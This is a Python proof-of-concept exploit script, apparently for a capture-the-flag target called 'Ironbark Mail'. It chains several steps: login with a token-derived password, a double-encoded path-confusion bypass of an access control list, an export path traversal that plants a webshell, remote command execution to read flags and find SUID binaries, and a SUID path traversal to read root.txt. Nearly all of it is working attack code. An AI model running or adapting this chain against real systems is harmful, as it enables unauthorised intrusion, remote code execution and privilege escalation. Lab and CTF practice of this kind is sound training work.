#!/usr/bin/env python3
"""
Ironbark Mail PoC — ProxyShell-style path confusion chain.
Usage: python exploit.py <host> --token <NNNN>
  --token  4-digit session code from GET http://<host>:8202/hmi/code.png
"""
import argparse, sys
import requests

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host", nargs="?", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8000)
    ap.add_argument("--token", type=int, required=True,
                    help="4-digit code from /hmi/code.png gauge")
    args = ap.parse_args()
    base = f"http://{args.host}:{args.port}"
    s    = requests.Session()

    # Step 1 — Login with session-code-derived password
    print("[*] Step 1: login")
    r = s.post(f"{base}/login",
               json={"user": "operator", "password": f"mail-op-{args.token}"},
               allow_redirects=False)
    if r.status_code not in (200, 302):
        print(f"[-] Login failed (wrong token?): {r.status_code} {r.text[:80]}")
        sys.exit(1)
    print("[+] Logged in")

    # Step 2 — Path confusion: double-encode /admin/config to bypass ACL
    # Raw:     /mail/..%252fadmin/config  → ACL sees /mail/... (allowed)
    # Decoded: /admin/config              → routes to backend admin
    print("[*] Step 2: path confusion → admin config")
    r = s.get(f"{base}/proxy", params={"path": "/mail/..%252fadmin/config"})
    if r.status_code != 200:
        print(f"[-] Path confusion failed: {r.status_code} {r.text[:120]}")
        sys.exit(1)
    export_key = r.json()["data"]["export_key"]
    print(f"[+] Export key: {export_key}")

    # Step 3 — Export with path traversal to plant webshell
    print("[*] Step 3: export path traversal → webshell")
    r = s.post(f"{base}/api/export",
               headers={"X-Export-Key": export_key},
               json={"dest": "../../www/s.py"})
    if r.status_code != 200:
        print(f"[-] Export failed: {r.status_code} {r.text[:80]}")
        sys.exit(1)
    print("[+] Webshell planted")

    # Step 4 — RCE via webshell; read user.txt
    print("[*] Step 4: RCE → user flag")
    r = s.get(f"{base}/shell", params={"cmd": "cat /home/operator/user.txt"})
    user_flag = r.json().get("$", "")
    print(f"[+] user.txt: {user_flag}")

    # Step 5 — Discover SUID binary via find
    print("[*] Step 5: find SUID binaries")
    r = s.get(f"{base}/shell", params={"cmd": "find / -perm -4000 2>/dev/null"})
    print(f"    {r.json().get('$','')}")

    # Step 6 — Read cron to understand mail-admin call pattern
    s.get(f"{base}/shell", params={"cmd": "cat /etc/cron.daily/healthcheck"})

    # Step 7 — SUID path traversal to read root.txt
    print("[*] Step 7: SUID path traversal → root flag")
    r = s.get(f"{base}/shell",
              params={"cmd": "/usr/local/bin/mail-admin --template ../../root/root.txt"})
    root_flag = r.json().get("$", "")
    print(f"[+] root.txt: {root_flag}")

    print("\n[*] Retrieving flags via API")
    print("    user:", s.get(f"{base}/flag/user").json())
    print("    root:", s.get(f"{base}/flag/root").json())

if __name__ == "__main__":
    main()
